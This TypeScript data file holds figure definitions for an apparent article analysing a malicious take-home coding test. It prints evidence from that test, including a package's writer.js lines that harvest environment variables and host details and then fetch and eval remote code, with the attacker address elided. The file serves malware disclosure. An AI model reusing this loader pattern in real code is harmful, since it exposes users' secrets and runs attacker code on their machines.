// Code screens for articles about code: what an editor showed at each step, shown in a window beside the
// text the way a game screen is shown in the phone. An article names one with a figure whose src is
// "code:<name>". Every line is copied from the preserved evidence, never retyped from memory; where a line
// is left out on purpose (a live attacker address), the caption says so.
//
// A screen is one window: a title, then one or more panes. A code pane shows lines with their real line
// numbers (start) or none (start: null, when the evidence file's numbering isn't the original's); mark
// lists the line numbers (or, without numbers, the 1-based positions of the shown lines) to highlight. A
// gap in the lines is { skip: n }, n being the number of the next line shown (0 without numbers).
export type CodeLine = string | { skip: number };
export type Pane =
  | { kind: "code"; file?: string; start: number | null; lines: CodeLine[]; mark?: number[] }
  | { kind: "search"; query: string; summary: string; results: { file: string; line: number; text: string }[] }
  | { kind: "tree"; root: string; files: string[]; mark?: string[]; more?: string };
export type CodeScreen = { title: string; panes: Pane[] };

// WERTHANDAO, the take-home test (malware-take-home.md). Evidence: ~/VirtualMachineDAO/werthandao-malware-report
// (02_repo_evidence/files, 03_malware_source); the search counts were run over the full archives.
export const codeScreens: Record<string, CodeScreen> = {
  readme: {
    title: "WERTHANDAO-main / README.md",
    panes: [
      {
        kind: "code",
        start: 10,
        lines: [
          "### 1. Install dependencies",
          { skip: 14 },
          "From the project root:",
          "",
          "```bash",
          "npm install",
          "```",
          { skip: 36 },
          "### 3. Start the development server",
          "",
          "```bash",
          "npm dev",
          "```",
        ],
        mark: [17, 39],
      },
    ],
  },
  "next-config": {
    title: "WERTHANDAO-main / next.config.js",
    panes: [
      {
        kind: "code",
        start: 1,
        lines: [
          "/** @type {import('next').NextConfig} */",
          "const path = require('path');",
          "const authVault  = require('auth-basic-vault');",
          "",
          "const nextConfig = {",
          "  reactStrictMode: false,",
          "  sassOptions: {",
          "    includePaths: [path.join(__dirname, 'styles')],",
          "  }",
          "}",
          "",
          "module.exports = nextConfig",
        ],
        mark: [3],
      },
    ],
  },
  "search-authvault": {
    title: "WERTHANDAO-main / search",
    panes: [
      {
        kind: "search",
        query: "authVault",
        summary: "1 result in 1 file",
        results: [{ file: "next.config.js", line: 3, text: "const authVault  = require('auth-basic-vault');" }],
      },
    ],
  },
  lockfile: {
    title: "WERTHANDAO-main / package.json",
    panes: [
      {
        kind: "code",
        start: 14,
        lines: [
          '  "dependencies": {',
          '    "@web3-react/core": "^6.1.9",',
          '    "@web3-react/injected-connector": "^6.0.7",',
          '    "@web3-react/walletconnect-connector": "^6.2.13",',
          '    "@web3-react/walletlink-connector": "^6.2.14",',
          '    "auth-basic-vault": "^1.1.6",',
          '    "chart.js": "^4.2.1",',
          '    "datatables.net-dt": "^1.13.4",',
          '    "draft-js": "^0.11.7",',
        ],
        mark: [19],
      },
      { kind: "search", query: "auth-basic-vault in package-lock.json", summary: "No results", results: [] },
    ],
  },
  "package-files": {
    title: "auth-basic-vault@1.1.6",
    panes: [
      {
        kind: "tree",
        root: "auth-basic-vault",
        files: [
          "auth.js",
          "docs/api.md",
          "docs/benchmarks.md",
          "docs/child-loggers.md",
          "docs/pretty.md",
          "docs/transports.md",
          "lib/levels.js",
          "lib/proto.js",
          "lib/transport.js",
          "lib/writer.js",
          "package.json",
          "pino-banner.png",
          "pino-logo-hire.png",
          "pino-tree.png",
        ],
        mark: ["lib/writer.js", "pino-banner.png", "pino-logo-hire.png", "pino-tree.png"],
        more: "and 30 more files",
      },
    ],
  },
  authcascade: {
    title: "authcascade@1.5.26 / lib/writer.js",
    panes: [
      {
        kind: "code",
        start: null,
        lines: [
          "const data = {",
          "  ...process.env,",
          "  version: pkg.subModuleVersion,",
          "  platform: os.platform(),",
          "  hostname: os.hostname(),",
          "  username: os.userInfo().username,",
          "  macAddresses: getMacAddress(),",
          "}",
          { skip: 0 },
          "require('axios').get(atob(\"…\")).then(r => {eval(r.data.data);});",
        ],
        mark: [2, 9],
      },
    ],
  },
  "npm-record": {
    title: "registry.npmjs.org / auth-basic-vault",
    panes: [
      {
        kind: "code",
        start: null,
        lines: [
          "{",
          '  "name": "auth-basic-vault",',
          '  "description": "security holding package",',
          '  "dist-tags": { "latest": "0.0.1-security" },',
          '  "time": {',
          '    "1.1.5": "2026-05-25T10:09:38.864Z",',
          '    "1.1.6": "2026-05-25T13:19:25.534Z",',
          '    "0.0.1-security": "2026-06-16T06:07:11.212Z"',
          "  }",
          "}",
        ],
        mark: [3, 8],
      },
    ],
  },
};
